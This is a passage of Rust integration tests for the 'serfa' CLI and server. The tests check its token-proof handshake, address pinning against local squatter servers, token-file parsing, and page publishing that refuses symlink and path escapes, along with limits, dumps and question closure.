        loop {
            let (mut stream, _) = listener.accept().await.unwrap();
            let mut buf = vec![0; 4096];
            let n = tokio::io::AsyncReadExt::read(&mut stream, &mut buf)
                .await
                .unwrap_or(0);
            let request = String::from_utf8_lossy(&buf[..n]).into_owned();
            kept.lock().unwrap().push_str(&request);
            let path = request.split(' ').nth(1).unwrap_or("/").to_owned();
            let res = reqwest::get(format!("http://{serfa}{path}")).await.unwrap();
            let status = res.status().as_u16();
            let body = res.text().await.unwrap();
            let reply = format!(
                "HTTP/1.1 {status} X\r\ncontent-type: application/json\r\ncontent-length: {}\r\nconnection: close\r\n\r\n{body}",
                body.len()
            );
            _ = tokio::io::AsyncWriteExt::write_all(&mut stream, reply.as_bytes()).await;
        }
    });
    (addr, seen)
}

/// A relay gets serfa's own proof, for serfa's address: it does not prove
/// the relay's, and the token stays home. On another port as on `[::1]`.
#[tokio::test]
async fn a_relay_never_gets_the_token() {
    let srv = start(|_, app| logo(app)).await;
    let port = srv.addr.rsplit(':').next().unwrap().to_owned();
    let (other, seen) = relay("127.0.0.1:0", srv.addr.clone()).await;
    let (v6, seen_v6) = relay(&format!("[::1]:{port}"), srv.addr.clone()).await;
    for addr in [&other, &v6] {
        let o = srv.cli(&["list", "--addr", addr]).await;
        assert_eq!(exit(&o), 7, "{addr}: {}", stderr(&o));
        assert!(stderr(&o).contains("did not prove"), "{}", stderr(&o));
    }
    for seen in [seen, seen_v6] {
        let seen = seen.lock().unwrap().to_ascii_lowercase();
        assert!(seen.contains("get /proof?challenge="), "{seen}");
        assert!(!seen.contains("authorization"), "{seen}");
    }
}

/// The two families of `localhost`, the one the system tries first ahead.
async fn localhost_families() -> (std::net::IpAddr, std::net::IpAddr) {
    let mut names = tokio::net::lookup_host("localhost:1").await.unwrap();
    let first = names.next().unwrap().ip();
    let Some(second) = names
        .map(|a| a.ip())
        .find(|ip| ip.is_ipv4() != first.is_ipv4())
    else {
        panic!("localhost names {first} only on this machine: the pin cannot be tested");
    };
    (first, second)
}

/// serfa on `listener`, with `logo`'s questions, given to the commands as
/// `localhost`. Every answer closes its connection, so each request of a
/// command connects anew and resolves `localhost` again, unless pinned.
/// `proved` runs once, at the first request (the proof), before serfa
/// answers it; serfa stops listening once `stop` ends.
async fn localhost_serfa<P, F>(
    listener: tokio::net::TcpListener,
    proved: P,
    stop: impl Future<Output = ()> + Send + 'static,
) -> Server
where
    P: FnOnce() -> F + Send + 'static,
    F: Future<Output = ()> + Send,
{
    let dir = tempfile::tempdir().unwrap();
    let db = dir.path().join("serfa.db");
    let app = serfa::App::open(&db);
    logo(&app);
    let port = listener.local_addr().unwrap().port();
    let proved = Arc::new(Mutex::new(Some(proved)));
    let router = app.router().layer(axum::middleware::from_fn(
        move |req: axum::extract::Request, next: axum::middleware::Next| {
            let proved = proved.lock().unwrap().take();
            async move {
                if let Some(proved) = proved {
                    proved().await;
                }
                let mut res = next.run(req).await;
                let close = axum::http::HeaderValue::from_static("close");
                res.headers_mut()
                    .insert(axum::http::header::CONNECTION, close);
                res
            }
        },
    ));
    let service = router.into_make_service_with_connect_info::<serfa::http::Local>();
    let serve = axum::serve(listener, service).with_graceful_shutdown(stop);
    tokio::spawn(async move { serve.await.unwrap() });
    Server {
        addr: format!("localhost:{port}"),
        db,
        dir,
        token: app.token.to_string(),
    }
}

/// `localhost` names 127.0.0.1 and [::1]: once serfa proved itself on one,
/// every later connection of the command goes to it (#133). serfa listens
/// on the family the system tries second; on the first, the same port
/// refuses during the proof, so the proof falls back to serfa, then a
/// squatter opens there: resolved again, `localhost` would reach it.
#[tokio::test]
async fn localhost_stays_on_the_address_that_proved_itself() {
    let (first, second) = localhost_families().await;
    let listener = tokio::net::TcpListener::bind((second, 0)).await.unwrap();
    let port = listener.local_addr().unwrap().port();
    // Bound, not listening: the port refuses on `first` until the proof.
    let socket = match first {
        std::net::IpAddr::V4(_) => tokio::net::TcpSocket::new_v4(),
        std::net::IpAddr::V6(_) => tokio::net::TcpSocket::new_v6(),
    }
    .unwrap();
    socket
        .bind((first, port).into())
        .unwrap_or_else(|e| panic!("{first} port {port}: {e}"));
    let seen = Arc::new(Mutex::new(String::new()));
    let (kept, opened) = (seen.clone(), Arc::new(Mutex::new(false)));
    let opens = opened.clone();
    let srv = localhost_serfa(
        listener,
        move || async move {
            let listener = socket.listen(16).unwrap().into_std().unwrap();
            listener.set_nonblocking(false).unwrap();
            squat_on(listener, "HTTP/1.1 200 OK", "[]", kept);
            *opens.lock().unwrap() = true;
        },
        std::future::pending(),
    )
    .await;

    let o = srv.cli(&["list"]).await;
    assert!(*opened.lock().unwrap(), "serfa got no proof");
    let got = seen.lock().unwrap().to_ascii_lowercase();
    assert!(
        !got.contains("authorization") && !got.contains(&srv.token),
        "{got}"
    );
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    assert!(stdout(&o).contains("logo"), "{}", stdout(&o));
    // The trap is set: resolved again, localhost reaches the squatter.
    let url = format!("http://localhost:{port}/forms");
    assert_eq!(reqwest::get(url).await.unwrap().text().await.unwrap(), "[]");
    assert!(seen.lock().unwrap().contains("GET /forms"));
}

/// The families swapped: serfa proves itself on the family the system
/// tries first, a squatter listens on the second, and serfa stops once it
/// proved itself. Pinned, the command finds serfa stopped; resolved again,
/// `localhost` would fall back to the squatter.
#[tokio::test]
async fn localhost_stays_on_a_serfa_that_stopped() {
    let (first, second) = localhost_families().await;
    let listener = tokio::net::TcpListener::bind((first, 0)).await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let squatter = std::net::TcpListener::bind((second, port))
        .unwrap_or_else(|e| panic!("{second} port {port}: {e}"));
    let seen = Arc::new(Mutex::new(String::new()));
    squat_on(squatter, "HTTP/1.1 200 OK", "[]", seen.clone());
    let (stopping, stop) = tokio::sync::oneshot::channel();
    let srv = localhost_serfa(
        listener,
        move || async move {
            stopping.send(()).unwrap();
            // The proof leaves once serfa refuses on `first`.
            while tokio::net::TcpStream::connect((first, port)).await.is_ok() {
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
        },
        async { stop.await.unwrap() },
    )
    .await;

    let o = srv.cli(&["list"]).await;
    let got = seen.lock().unwrap().to_ascii_lowercase();
    assert!(
        !got.contains("authorization") && !got.contains(&srv.token),
        "{got}"
    );
    assert_eq!(exit(&o), 6, "{}", stderr(&o));
    assert!(stderr(&o).contains("does not answer"), "{}", stderr(&o));
    assert_eq!(stdout(&o), "");
    // The trap is set: resolved again, localhost falls back to the squatter.
    let url = format!("http://localhost:{port}/forms");
    assert_eq!(reqwest::get(url).await.unwrap().text().await.unwrap(), "[]");
}

#[tokio::test]
async fn publish_open_list_and_unpublish() {
    let srv = start(|_, _| {}).await;
    let site = srv.dir.path().join("site");
    let assets = site.join("assets");
    std::fs::create_dir_all(&assets).unwrap();
    let html = r##"<img SRC="assets/pixel%20one.png?version=2"><img src=absent.png>
                  <a href="#about">About</a><script>const text = '<img src=fake.png>';</script>"##;
    let source = site.join("report.html");
    std::fs::write(&source, html).unwrap();
    let png = b"\x89PNG\r\n\x1a\n";
    std::fs::write(assets.join("pixel one.png"), png).unwrap();
    std::fs::write(site.join("private.pkl"), b"not selected").unwrap();
    let source = source.to_str().unwrap();
    let port = srv.addr.rsplit(':').next().unwrap();
    let localhost = format!("localhost:{port}");

    let published = srv
        .cli(&[
            "publish",
            "annonces/notes",
            source,
            "assets",
            "--addr",
            &localhost,
        ])
        .await;
    assert_eq!(exit(&published), 0, "{}", stderr(&published));
    assert!(stderr(&published).contains("absent.png"));
    assert!(!stderr(&published).contains("fake.png"));
    assert!(!stderr(&published).contains("pixel"));
    let url = reqwest::Url::parse(stdout(&published).trim()).unwrap();
    assert_eq!(url.host_str(), Some("127.0.0.1"));
    let browser = reqwest::Client::new();
    assert_eq!(
        browser
            .get(url.clone())
            .send()
            .await
            .unwrap()
            .text()
            .await
            .unwrap(),
        html
    );
    let image = browser
        .get(url.join("assets/pixel%20one.png?version=2").unwrap())
        .send()
        .await
        .unwrap();
    assert_eq!(image.status(), 200);
    assert_eq!(image.headers()["content-type"], "image/png");
    assert_eq!(image.bytes().await.unwrap().as_ref(), png);
    assert_eq!(
        browser
            .get(url.join("private.pkl").unwrap())
            .send()
            .await
            .unwrap()
            .status(),
        404
    );

    let other = srv
        .cli(&["publish", "annonces-archives/notes", source, "--json"])
        .await;
    assert_eq!(exit(&other), 0, "{}", stderr(&other));
    assert!(serde_json::from_str::<Value>(&stdout(&other)).unwrap()["url"].is_string());
    let broad = srv.cli(&["pages", "annonces", "--json"]).await;
    assert_eq!(exit(&broad), 0, "{}", stderr(&broad));
    let pages: Vec<Value> = serde_json::from_str(&stdout(&broad)).unwrap();
    assert_eq!(pages.len(), 2);
    let list = srv
        .cli(&["pages", "annonces/", "--json", "--addr", &localhost])
        .await;
    assert_eq!(exit(&list), 0, "{}", stderr(&list));
    let pages: Vec<Value> = serde_json::from_str(&stdout(&list)).unwrap();
    assert_eq!(pages.len(), 1);
    assert_eq!(pages[0]["id"], "annonces/notes");
    assert_eq!(pages[0]["url"], url.as_str());
    assert_eq!(pages[0]["files"], 2);
    assert_eq!(pages[0]["bytes"], html.len() + png.len());
    let removed = srv.cli(&["unpublish", "annonces/notes"]).await;
    assert_eq!(exit(&removed), 0, "{}", stderr(&removed));
    assert_eq!(browser.get(url).send().await.unwrap().status(), 404);
    assert_eq!(exit(&srv.cli(&["unpublish", "annonces/notes"]).await), 3);
}

#[tokio::test]
async fn publish_refuses_links_and_outside_resources() {
    use std::os::unix::fs::symlink;

    let srv = start(|_, _| {}).await;
    let site = srv.dir.path().join("site");
    let assets = site.join("assets");
    std::fs::create_dir_all(&assets).unwrap();
    let source = site.join("report.html");
    let outside = srv.dir.path().join("outside.png");
    let outside_dir = srv.dir.path().join("outside");
    std::fs::create_dir(&outside_dir).unwrap();
    std::fs::write(&outside, b"private").unwrap();
    // Behind the link, the file exists: only the link refuses it.
    std::fs::write(outside_dir.join("figure.png"), b"private").unwrap();
    std::fs::write(&source, b"<p>safe</p>").unwrap();
    symlink(&outside, assets.join("leak.png")).unwrap();
    symlink(&outside_dir, site.join("escape")).unwrap();
    symlink(&source, site.join("alias.html")).unwrap();
    let alias = site.join("alias.html");
    // A folder on the way to the HTML file is not crossed through a link either.
    symlink(&site, srv.dir.path().join("linked")).unwrap();
    let linked = srv.dir.path().join("linked/report.html");
    for (source, extra) in [
        (&source, Some("assets")),
        (&source, Some("assets/leak.png")),
        (&source, Some("escape/figure.png")),
        (&source, Some("../outside.png")),
        (&source, outside.to_str()),
        (&alias, None),
        (&linked, None),
    ] {
        let mut args = vec!["publish", "redacted", source.to_str().unwrap()];
        args.extend(extra);
        let refused = srv.cli(&args).await;
        assert_eq!(exit(&refused), 4, "{args:?}: {}", stderr(&refused));
        assert!(stdout(&refused).is_empty());
    }
    let list = srv.cli(&["pages", "--json"]).await;
    assert_eq!(stdout(&list), "[]\n");
}

/// The CLI names itself to the server (`docs/cli.md`, « Le client »).
#[tokio::test]
async fn the_cli_names_itself() {
    let srv = start(|_, _| {}).await;
    let (squat, seen) = squatter("HTTP/1.1 503 Service Unavailable", "{}");
    srv.cli(&["list", "--addr", &squat]).await;
    let seen = seen.lock().unwrap().to_ascii_lowercase();
    let agent = format!("user-agent: serfa-cli/{}\r\n", env!("CARGO_PKG_VERSION"));
    assert!(seen.contains(&agent), "{seen}");
}

/// A serfa that proves itself with a body of its own: `pieces` gets the
/// proof, and gives the body in pieces, written 100 ms apart.
fn prove_in_pieces(token: &str, pieces: fn(&str) -> Vec<String>) -> String {
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = listener.local_addr().unwrap().to_string();
    let (token, at) = (token.to_owned(), addr.clone());
    std::thread::spawn(move || {
        let (mut stream, _) = listener.accept().unwrap();
        let mut buf = [0; 4096];
        let n = std::io::Read::read(&mut stream, &mut buf).unwrap();
        let request = String::from_utf8_lossy(&buf[..n]).into_owned();
        let challenge = &request.split_once("challenge=").unwrap().1[..64];
        let body = format!(
            r#"{{"proof":"{}"}}"#,
            serfa::token::proof(&token, challenge, &at)
        );
        let pieces = pieces(&body);
        let length: usize = pieces.iter().map(String::len).sum();
        let head = format!(
            "HTTP/1.1 200 OK\r\ncontent-type: application/json\r\ncontent-length: {length}\r\nconnection: close\r\n\r\n"
        );
        _ = stream.write_all(head.as_bytes());
        for piece in pieces {
            _ = stream.write_all(piece.as_bytes());
            _ = stream.flush();
            std::thread::sleep(std::time::Duration::from_millis(100));
        }
    });
    addr
}

/// The proof is read whole, however it comes, within its bound of 1 KiB:
/// 1 KiB of proof, then one byte more, is no proof.
#[tokio::test]
async fn a_proof_is_read_whole() {
    let srv = start(|_, _| {}).await;
    let halves = prove_in_pieces(&srv.token, |body| {
        let (a, b) = body.split_at(10);
        vec![a.into(), b.into()]
    });
    let o = srv.cli(&["dashboard", "--addr", &halves]).await;
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    let longer = prove_in_pieces(&srv.token, |body| vec![format!("{body:<1024}"), "x".into()]);
    let o = srv.cli(&["dashboard", "--addr", &longer]).await;
    assert_eq!(exit(&o), 7, "{}", stderr(&o));
    assert!(stderr(&o).contains("did not prove"), "{}", stderr(&o));
    assert_eq!(stdout(&o), "");
}

/// The token file holds 64 hex digits, with blanks up to 1 KiB, and
/// nothing else; a file that cannot be opened says why.
#[tokio::test]
async fn a_token_file_holds_the_token_only() {
    use std::os::unix::fs::PermissionsExt;
    let srv = start(|_, _| {}).await;
    let other = tempfile::tempdir().unwrap();
    let data = other.path().join("serfa.db").display().to_string();
    let token = other.path().join("token");
    for (text, ok) in [
        (format!("{}\n{}", srv.token, " ".repeat(1024 - 65)), true),
        (srv.token[..63].to_owned(), false),
        (format!("{}g", &srv.token[..63]), false),
    ] {
        std::fs::write(&token, &text).unwrap();
        std::fs::set_permissions(&token, std::fs::Permissions::from_mode(0o600)).unwrap();
        let o = srv.cli(&["list", "--data", &data]).await;
        if ok {
            assert_eq!(exit(&o), 0, "{}", stderr(&o));
        } else {
            assert_eq!(exit(&o), 7, "{text:?}");
            assert!(stderr(&o).contains("not a serfa token"), "{}", stderr(&o));
        }
    }
    // Beside a file, not in a folder: it cannot be opened, and is no link.
    let file = other.path().join("file");
    std::fs::write(&file, "").unwrap();
    let data = file.join("serfa.db").display().to_string();
    let o = srv.cli(&["list", "--data", &data]).await;
    assert_eq!(exit(&o), 7, "{}", stderr(&o));
    assert!(
        stderr(&o).contains("cannot read the token at"),
        "{}",
        stderr(&o)
    );
}

/// A server that proved itself, then refuses without the contract's body:
/// the token is refused (7).
#[tokio::test]
async fn a_refusal_without_a_body_is_the_token_refused() {
    let srv = start(|_, _| {}).await;
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = listener.local_addr().unwrap().to_string();
    let token = srv.token.clone();
    std::thread::spawn(move || {
        prove(&listener, &token);
        let (mut stream, _) = listener.accept().unwrap();
        let _ = std::io::Read::read(&mut stream, &mut [0; 4096]);
        let reply = "HTTP/1.1 401 Unauthorized\r\ncontent-length: 0\r\nconnection: close\r\n\r\n";
        let _ = stream.write_all(reply.as_bytes());
    });
    let o = srv.cli(&["list", "--addr", &addr]).await;
    assert_eq!(exit(&o), 7, "{}", stderr(&o));
    assert!(
        stderr(&o).contains("serfa refused the token"),
        "{}",
        stderr(&o)
    );
}

/// Updated but not restarted, the serfa that runs does not know the routes
/// of the command: the error says to restart it.
#[tokio::test]
async fn an_unknown_route_says_to_restart_serfa() {
    let srv = start(|_, _| {}).await;
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = listener.local_addr().unwrap().to_string();
    let token = srv.token.clone();
    std::thread::spawn(move || {
        prove(&listener, &token);
        let (mut stream, _) = listener.accept().unwrap();
        let _ = std::io::Read::read(&mut stream, &mut [0; 4096]);
        let body = r#"{"error":{"code":"route_not_found","message":"no such route"}}"#;
        let len = body.len();
        let reply = format!(
            "HTTP/1.1 404 Not Found\r\ncontent-length: {len}\r\nconnection: close\r\n\r\n{body}"
        );
        let _ = stream.write_all(reply.as_bytes());
    });
    let o = srv.cli(&["list", "--addr", &addr]).await;
    assert_eq!(exit(&o), 1, "{}", stderr(&o));
    assert!(
        stderr(&o).contains("restart serfa): no such route"),
        "{}",
        stderr(&o)
    );
}

/// Nobody left to read the standard output: 0, quietly.
#[tokio::test]
async fn a_closed_pipe_ends_quietly() {
    let srv = start(|_, app| logo(app)).await;
    let (addr, db, home) = (srv.addr.clone(), srv.db.clone(), srv.dir.path().to_owned());
    let o = tokio::task::spawn_blocking(move || {
        let mut child = Command::new(env!("CARGO_BIN_EXE_serfa"))
            .args(["list", "--addr", &addr, "--data"])
            .arg(&db)
            .env("HOME", home)
            .env_remove("SERFA_ADDR")
            .stdin(Stdio::null())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .unwrap();
        // The only reader of the pipe: every write fails with EPIPE.
        drop(child.stdout.take());
        bounded::output(child, bounded::LIMIT)
    })
    .await
    .unwrap();
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    assert_eq!(stderr(&o), "");
}

/// `ask` takes up to 1 MiB, the limit included: a body of exactly 1 MiB
/// creates the question; a schema of 1 MiB on the standard input is read,
/// then refused with its id around it, before anything is sent.
#[tokio::test]
async fn ask_takes_up_to_the_limit() {
    let (srv, app) = start_app(|_, _| {}).await;
    let empty = r#"{"description":""}"#.len();
    let fill = |len: usize| format!(r#"{{"description":"{}"}}"#, "x".repeat(len - empty));
    let around = r#"{"id":"big","schema":}"#.len();
    let schema = srv.dir.path().join("schema.json");
    std::fs::write(&schema, fill((1 << 20) - around)).unwrap();
    let schema = schema.display().to_string();
    let o = srv.cli(&["ask", "big", "--schema", &schema]).await;
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    assert!(app.serfa.get("big").is_ok());

    let o = srv
        .cli_with(&["ask", "piped", "--schema", "-"], &fill(1 << 20))
        .await;
    assert_eq!(exit(&o), 4, "{}", stderr(&o));
    assert!(
        stderr(&o).contains("schema and id together"),
        "{}",
        stderr(&o)
    );
    assert!(app.serfa.get("piped").is_err(), "nothing created");
}

/// A serfa that proves itself, then sends a dump that is not a base; once
/// the CLI writes it beside `file`, the partial copy is removed (`gone`),
/// or the folder closed to writes.
fn fake_dump(token: &str, dir: PathBuf, gone: bool) -> String {
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = listener.local_addr().unwrap().to_string();
    let token = token.to_owned();
    std::thread::spawn(move || {
        prove(&listener, &token);
        let (mut stream, _) = listener.accept().unwrap();
        let _ = std::io::Read::read(&mut stream, &mut [0; 4096]);
        let head = "HTTP/1.1 200 OK\r\ncontent-type: application/vnd.sqlite3\r\ncontent-length: 8\r\nconnection: close\r\n\r\nnot ";
        stream.write_all(head.as_bytes()).unwrap();
        let partial = (0..200)
            .find_map(|_| {
                let found = std::fs::read_dir(&dir).unwrap().find_map(|e| {
                    let path = e.unwrap().path();
                    path.to_string_lossy()
                        .contains("serfa-partial")
                        .then_some(path)
                });
                if found.is_none() {
                    std::thread::sleep(std::time::Duration::from_millis(50));
                }
                found
            })
            .expect("a partial copy");
        if gone {
            std::fs::remove_file(partial).unwrap();
        } else {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o500)).unwrap();
        }
        let _ = stream.write_all(b"base");
    });
    addr
}

/// `dump` says when it leaves a partial copy behind, and only then.
#[tokio::test]
async fn dump_names_a_partial_copy_left_behind() {
    use std::os::unix::fs::PermissionsExt;
    let srv = start(|_, _| {}).await;
    for gone in [true, false] {
        let dir = srv.dir.path().join(format!("out-{gone}"));
        std::fs::create_dir(&dir).unwrap();
        let addr = fake_dump(&srv.token, dir.clone(), gone);
        let copy = dir.join("copy.db").display().to_string();
        let o = srv.cli(&["dump", &copy, "--addr", &addr]).await;
        std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o700)).unwrap();
        assert_eq!(exit(&o), 1, "{}", stderr(&o));
        let warned = stderr(&o).contains("serfa: cannot remove ");
        assert_eq!(warned, !gone, "gone: {gone}: {}", stderr(&o));
    }
}

/// A terminal: its master side, and its slave side for a child's
/// standard input.
fn pty() -> (std::fs::File, std::os::fd::OwnedFd) {
    use std::os::fd::FromRawFd;
    let (mut master, mut slave) = (0, 0);
    // SAFETY: openpty writes two descriptors, owned from here on.
    let opened = unsafe {
        libc::openpty(
            &mut master,
            &mut slave,
            std::ptr::null_mut(),
            std::ptr::null_mut(),
            std::ptr::null_mut(),
        )
    };
    assert_eq!(opened, 0, "{}", std::io::Error::last_os_error());
    // SAFETY: both descriptors are open, and nothing else owns them.
    unsafe {
        (
            std::fs::File::from_raw_fd(master),
            std::os::fd::OwnedFd::from_raw_fd(slave),
        )
    }
}

/// `serfa answer <id>` alone is a usage error that shows both ways to give
/// the JSON: at a terminal it asks nothing, and a piped JSON is read only
/// with `-`.
#[tokio::test]
async fn answer_without_a_value_shows_both_forms() {
    let (srv, app) = start_app(|_, app| logo(app)).await;
    let (addr, db, home) = (srv.addr.clone(), srv.db.clone(), srv.dir.path().to_owned());
    let at_a_terminal = tokio::task::spawn_blocking(move || {
        let (_terminal, slave) = pty();
        let child = Command::new(env!("CARGO_BIN_EXE_serfa"))
            .args(["answer", "logo", "--addr", &addr, "--data"])
            .arg(&db)
            .env("HOME", home)
            .env_remove("SERFA_ADDR")
            .stdin(Stdio::from(slave))
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .unwrap();
        bounded::output(child, std::time::Duration::from_secs(10))
    })
    .await
    .unwrap();
    let piped = srv
        .cli_with(&["answer", "logo"], r#"{"color":"blue"}"#)
        .await;
    for o in [at_a_terminal, piped] {
        assert_eq!(exit(&o), 2, "{}", stderr(&o));
        assert!(stdout(&o).is_empty(), "{}", stdout(&o));
        let why = stderr(&o);
        for form in ["serfa answer <id> <json>", "serfa answer <id> -"] {
            assert!(why.contains(form), "{form:?} missing from: {why}");
        }
    }
    assert_eq!(app.serfa.get("logo").unwrap().answers.len(), 2);
}

/// What the server would refuse, the CLI refuses before sending the page:
/// its error has no `request_id`. A page at the limit goes through.
#[tokio::test]
async fn publish_refuses_before_sending() {
    let srv = start(|_, _| {}).await;
    let site = srv.dir.path().join("site");
    let many = site.join("many");
    std::fs::create_dir_all(&many).unwrap();
    for n in 0..1000 {
        std::fs::write(many.join(format!("{n}.txt")), b"").unwrap();
    }
    std::fs::write(site.join("notes.pkl"), b"not a page file").unwrap();
    let source = site.join("report.html");
    std::fs::write(&source, b"<p>page</p>").unwrap();
    let source = source.to_str().unwrap();
    // 1000 files beside the HTML file: 1001 in the tar.
    for resource in ["notes.pkl", "many"] {
        let refused = srv
            .cli(&["publish", "demo", source, resource, "--json"])
            .await;
        assert_eq!(exit(&refused), 4, "{resource}: {}", stderr(&refused));
        let error: Value = serde_json::from_str(&stderr(&refused)).unwrap();
        assert_eq!(
            error["error"]["code"], "request_invalid",
            "{resource}: {error}"
        );
        assert!(
            error["error"]["request_id"].is_null(),
            "{resource}: {error}"
        );
    }
    let list = srv.cli(&["pages", "--json"]).await;
    assert_eq!(stdout(&list), "[]\n");

    let full = site.join("full.html");
    let mut page = b"<p>x</p>".to_vec();
    page.resize(64 << 20, b' ');
    std::fs::write(&full, page).unwrap();
    let published = srv.cli(&["publish", "full", full.to_str().unwrap()]).await;
    assert_eq!(exit(&published), 0, "{}", stderr(&published));
}

/// The `.DS_Store` that the Finder leaves in a folder is not published, and
/// does not refuse the folder; any other file out of the rule still does.
#[tokio::test]
async fn publish_skips_the_file_of_the_finder() {
    let srv = start(|_, _| {}).await;
    let site = srv.dir.path().join("site");
    let nested = site.join("figures/more");
    std::fs::create_dir_all(&nested).unwrap();
    std::fs::write(site.join("report.html"), "<p>page</p>").unwrap();
    std::fs::write(nested.join("a.txt"), "a").unwrap();
    std::fs::write(site.join("figures/.DS_Store"), "Bud1").unwrap();
    std::fs::write(nested.join(".DS_Store"), "Bud1").unwrap();
    let source = site.join("report.html").display().to_string();
    let o = srv.cli(&["publish", "demo", &source, "figures"]).await;
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    let o = srv.cli(&["pages", "--json"]).await;
    let pages: Value = serde_json::from_str(&stdout(&o)).unwrap();
    assert_eq!(pages[0]["files"], 2, "the HTML file and a.txt: {pages}");

    // Named on the command line, it is refused as any file of its kind.
    let o = srv
        .cli(&["publish", "demo", &source, "figures/.DS_Store"])
        .await;
    assert_eq!(exit(&o), 4, "{}", stderr(&o));
    std::fs::write(nested.join(".hidden"), "x").unwrap();
    let o = srv.cli(&["publish", "demo", &source, "figures"]).await;
    assert_eq!(exit(&o), 4);
    assert!(stderr(&o).contains("figures/more/.hidden: "));
}

/// A path that is not there says which folder it was looked for in: the one
/// of the HTML file, not the current one.
#[tokio::test]
async fn publish_says_where_it_looked() {
    let srv = start(|_, _| {}).await;
    // As the system names it: /private/var… on macOS.
    let site = srv.dir.path().canonicalize().unwrap().join("site");
    std::fs::create_dir(&site).unwrap();
    std::fs::write(site.join("report.html"), "<p>page</p>").unwrap();
    let source = site.join("report.html").display().to_string();
    for missing in ["nowhere.png", "no/where.png"] {
        let o = srv.cli(&["publish", "demo", &source, missing]).await;
        assert_eq!(exit(&o), 4, "{}", stderr(&o));
        let said = format!(
            "serfa: {missing}: not found in {}, the HTML file's folder\n",
            site.display()
        );
        assert_eq!(stderr(&o), said);
    }
}

/// Only a local reference missing from the bundle is warned of: an absolute
/// URL, with or without its scheme, points outside on purpose.
#[tokio::test]
async fn publish_warns_only_of_local_references() {
    let srv = start(|_, _| {}).await;
    let site = srv.dir.path().join("site");
    std::fs::create_dir(&site).unwrap();
    let source = site.join("report.html");
    // A charset <meta> suspends the parser: the check reads on after it.
    std::fs::write(
        &source,
        r#"<meta charset="utf-8"><script src="https://cdn.example.org/full.js"></script>
           <script src="//cdn.example.org/relative.js"></script><img src="absent.png">"#,
    )
    .unwrap();
    let published = srv
        .cli(&["publish", "demo", source.to_str().unwrap()])
        .await;
    assert_eq!(exit(&published), 0, "{}", stderr(&published));
    assert!(stderr(&published).contains("absent.png"));
    assert!(!stderr(&published).contains("cdn.example.org"));
    assert!(!stderr(&published).contains("not checked"));
}

/// Nested elements cost the parser more than linear time: minutes for
/// 256 KiB in a debug build. The reference check gives up within its
/// budget, says so, and the page is sent anyway.
#[tokio::test]
async fn publish_does_not_wait_on_a_page_too_costly_to_check() {
    let srv = start(|_, _| {}).await;
    let site = srv.dir.path().join("site");
    std::fs::create_dir(&site).unwrap();
    let source = site.join("report.html");
    let html = format!("<img src=absent.png>{}", "<div>".repeat((256 << 10) / 5));
    std::fs::write(&source, &html).unwrap();
    let published = srv
        .cli(&["publish", "demo", source.to_str().unwrap()])
        .await;
    assert_eq!(exit(&published), 0, "{}", stderr(&published));
    assert_eq!(
        stderr(&published),
        "warning: references not checked: the HTML file is too complex to analyze\n"
    );
    let url = stdout(&published);
    let served = reqwest::get(url.trim())
        .await
        .unwrap()
        .text()
        .await
        .unwrap();
    assert_eq!(served, html);
}

/// `ask --supersedes --follows`, `close`, `link` and `reopen` (contract
/// v5), and an answer to a closed question.
#[tokio::test]
async fn close_link_and_reopen() {
    let srv = start(|_, app| logo(app)).await;
    let o = srv
        .cli_with(
            &[
                "ask",
                "v2",
                "--schema",
                "-",
                "--supersedes",
                "logo",
                "--follows",
                "older",
            ],
            "{}",
        )
        .await;
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    let o = srv.cli(&["show", "logo"]).await;
    let shown = stdout(&o);
    assert!(
        shown.contains("\nClosed ") && shown.contains(" · superseded by v2 · account_token"),
        "{shown}"
    );
    assert!(
        shown.contains("\n\nLinks\n  superseded_by   v2   open"),
        "{shown}"
    );

    // Several at once; closed already (5).
    let o = srv
        .cli(&["close", "older", "--comment", "plus\nutile"])
        .await;
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    assert_eq!(stdout(&o), "closed older: cancelled\n");
    let o = srv
        .cli(&["close", "older", "v2", "--superseded-by", "logo"])
        .await;
    assert_eq!(exit(&o), 5, "{}", stderr(&o));
    assert!(stderr(&o).contains("closed already"), "{}", stderr(&o));
    let o = srv.cli(&["close", "nope"]).await;
    assert_eq!(exit(&o), 3);
    let o = srv.cli(&["show", "older"]).await;
    assert!(
        stdout(&o).contains("· cancelled · account_token\n  comment: plus\n           utile"),
        "{}",
        stdout(&o)
    );
    let o = srv.cli(&["show", "v2", "--json"]).await;
    let v2: Value = serde_json::from_str(&stdout(&o)).unwrap();
    assert!(v2.get("closure").is_none(), "{v2}");

    // A link after the fact.
    let o = srv
        .cli(&["link", "v2", "--follows", "logo", "--json"])
        .await;
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    let v2: Value = serde_json::from_str(&stdout(&o)).unwrap();
    assert_eq!(
        v2["links"],
        json!([
            {"id": "logo", "relation": "supersedes", "state": "superseded"},
            {"id": "older", "relation": "follows", "state": "cancelled"},
            {"id": "logo", "relation": "follows", "state": "superseded"},
        ])
    );
    let o = srv.cli(&["link", "v2", "--follows", "nope"]).await;
    assert_eq!(exit(&o), 3);

    // An answer to a closed question is one more answer.
    let o = srv.cli(&["answer", "logo", "--comment", "after"]).await;
    assert_eq!((exit(&o), stderr(&o)), (0, String::new()));
    assert!(stdout(&o).contains("  valid\n"), "{}", stdout(&o));

    // Reopened, all or none: its link stays, its closure goes.
    let o = srv.cli(&["reopen", "logo", "v2"]).await;
    assert_eq!(exit(&o), 5, "{}", stderr(&o));
    assert!(stderr(&o).contains("open already"), "{}", stderr(&o));
    let o = srv.cli(&["reopen", "logo", "older"]).await;
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
